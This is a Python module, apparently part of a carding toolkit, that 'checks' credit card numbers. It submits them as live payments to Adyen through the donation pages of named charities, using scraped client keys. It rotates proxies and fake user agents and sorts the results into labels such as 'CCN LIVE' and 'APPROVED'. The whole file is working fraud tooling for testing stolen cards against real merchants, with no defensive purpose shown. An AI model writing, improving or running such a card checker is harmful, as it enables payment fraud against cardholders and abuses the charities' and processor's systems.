"""
Adyen Payment Gateway - Auth Check
Uses Adyen's Web Drop-in/Components for card verification

API Flow:
1. Find merchant using Adyen checkout
2. Extract client key and environment
3. Create encrypted card data
4. Submit to Adyen's payment endpoint
"""

import requests
import re
import json
import random
import base64
import hashlib
from typing import Tuple, Optional, Dict
from faker import Faker
from user_agent import generate_user_agent
from datetime import datetime
import warnings
warnings.filterwarnings('ignore')

# Adyen API endpoints
ADYEN_CHECKOUT_LIVE = "https://checkoutshopper-live.adyen.com"
ADYEN_CHECKOUT_TEST = "https://checkoutshopper-test.adyen.com"

# Merchants using Adyen (e-commerce platforms)
MERCHANT_SITES = [
    "https://www.kiva.org/donate/supportus",
    "https://donate.directrelief.org/",
]

# Direct Adyen client keys (scraped from merchant sites)
ADYEN_CLIENT_KEYS = {
    "kiva.org": "live_6327d0d3c388fa236cc1717c8b59c6b2",
    "directrelief.org": "live_h5ocNWNpicLCfBJvLialXsb900SaJnJs",
}


def _find_adyen_credentials(html: str) -> Dict:
    """
    Extract Adyen configuration from page
    Returns dict with clientKey, environment, etc.
    """
    config = {}
    
    # Client Key patterns
    key_patterns = [
        r'clientKey["\s:=\']+["\']?(live_[A-Za-z0-9]+)',
        r'clientKey["\s:=\']+["\']?(test_[A-Za-z0-9]+)',
        r'"clientKey"\s*:\s*"([^"]+)"',
    ]
    
    for pattern in key_patterns:
        match = re.search(pattern, html)
        if match:
            config['clientKey'] = match.group(1)
            config['environment'] = 'live' if 'live_' in match.group(1) else 'test'
            break
    
    # Merchant account
    merchant_patterns = [
        r'merchantAccount["\s:=\']+["\']?([A-Za-z0-9]+)',
        r'"merchantAccount"\s*:\s*"([^"]+)"',
    ]
    
    for pattern in merchant_patterns:
        match = re.search(pattern, html)
        if match:
            config['merchantAccount'] = match.group(1)
            break
    
    return config


def _create_adyen_payment(session: requests.Session, config: Dict,
                          card_num: str, card_mon: str, card_yer: str,
                          card_cvc: str, amount: str = "100",
                          currency: str = "USD") -> Tuple[Optional[str], Optional[str]]:
    """
    Create payment via Adyen checkout
    Returns (result_code, error)
    """
    
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    base_url = ADYEN_CHECKOUT_LIVE if config.get('environment') == 'live' else ADYEN_CHECKOUT_TEST
    
    # Adyen uses encrypted card data or raw card data depending on integration
    # For CSE (Client-Side Encryption), we'd need to encrypt
    # For server-side, we can use raw data
    
    payload = {
        "amount": {
            "value": int(float(amount) * 100),  # Amount in minor units
            "currency": currency
        },
        "paymentMethod": {
            "type": "scheme",
            "number": card_num,
            "expiryMonth": card_mon,
            "expiryYear": year,
            "cvc": card_cvc,
            "holderName": "Test Card"
        },
        "reference": f"ref_{random.randint(100000, 999999)}",
        "merchantAccount": config.get('merchantAccount', 'TEST'),
        "returnUrl": "https://example.com/return",
        "channel": "Web"
    }
    
    headers = {
        'Content-Type': 'application/json',
        'Accept': 'application/json',
        'X-API-Key': config.get('clientKey', ''),
    }
    
    try:
        r = session.post(f"{base_url}/v69/payments", json=payload, headers=headers, timeout=20)
        
        data = r.json()
        
        result_code = data.get('resultCode', '')
        
        if result_code == 'Authorised':
            return "APPROVED", None
        elif result_code == 'Refused':
            refusal_reason = data.get('refusalReason', 'Unknown')
            refusal_code = data.get('refusalReasonCode', '')
            
            if 'CVC' in refusal_reason.upper():
                return None, "CVV_MISMATCH"
            if 'Expired' in refusal_reason:
                return None, "EXPIRED"
            if 'Invalid' in refusal_reason:
                return None, "INVALID_CARD"
            if 'Not enough' in refusal_reason or 'Insufficient' in refusal_reason:
                return None, "INSUFFICIENT_FUNDS"
                
            return None, f"{refusal_code}: {refusal_reason[:30]}"
        elif result_code == 'RedirectShopper':
            return "3DS_REQUIRED", None
        elif result_code == 'ChallengeShopper':
            return "3DS_CHALLENGE", None
        else:
            return None, f"Unknown result: {result_code}"
            
    except Exception as e:
        return None, str(e)[:40]


def adyen_auth_check(card_num: str, card_mon: str, card_yer: str, 
                     card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via Adyen payment gateway
    
    Returns: (status_message, success)
    """
    from gates.utilities import parse_proxy
    
    session = requests.Session()
    if proxy:
        proxies = parse_proxy(proxy)
        if proxies:
            session.proxies = proxies
    
    ua = generate_user_agent()
    fake = Faker()
    
    headers = {
        'User-Agent': ua,
        'Accept': 'application/json',
        'Content-Type': 'application/json',
    }
    
    # Try each pre-scraped client key directly
    for merchant, client_key in ADYEN_CLIENT_KEYS.items():
        try:
            config = {
                'clientKey': client_key,
                'environment': 'live' if client_key.startswith('live_') else 'test',
                'merchantAccount': merchant.replace('.', '').upper()
            }
            
            # Attempt payment
            result, error = _create_adyen_payment(
                session, config, card_num, card_mon, card_yer, card_cvc
            )
            
            if error:
                if error == "CVV_MISMATCH":
                    return ("CCN LIVE ✅ CVV Mismatch (Adyen)", True)
                elif error == "EXPIRED":
                    return ("DECLINED ❌ Expired Card", True)
                elif error == "INVALID_CARD":
                    return ("DECLINED ❌ Invalid Card", True)
                elif error == "INSUFFICIENT_FUNDS":
                    return ("CCN LIVE ✅ Insufficient Funds (Adyen)", True)
                else:
                    return (f"DECLINED ❌ {error}", True)
            
            if result == "APPROVED":
                return ("APPROVED ✅ Card Authorized (Adyen)", True)
            elif result in ["3DS_REQUIRED", "3DS_CHALLENGE"]:
                return ("CCN LIVE ✅ 3DS Required (Adyen)", True)
                
        except requests.exceptions.Timeout:
            continue
        except Exception as e:
            continue
    
    return ("DECLINED ❌ No Adyen merchant accessible", False)


def health_check() -> bool:
    """Quick health check"""
    try:
        r = requests.get(f"{ADYEN_CHECKOUT_LIVE}/checkoutshopper/sdk/3.18.2/adyen.js", timeout=5)
        return r.status_code == 200
    except:
        return False
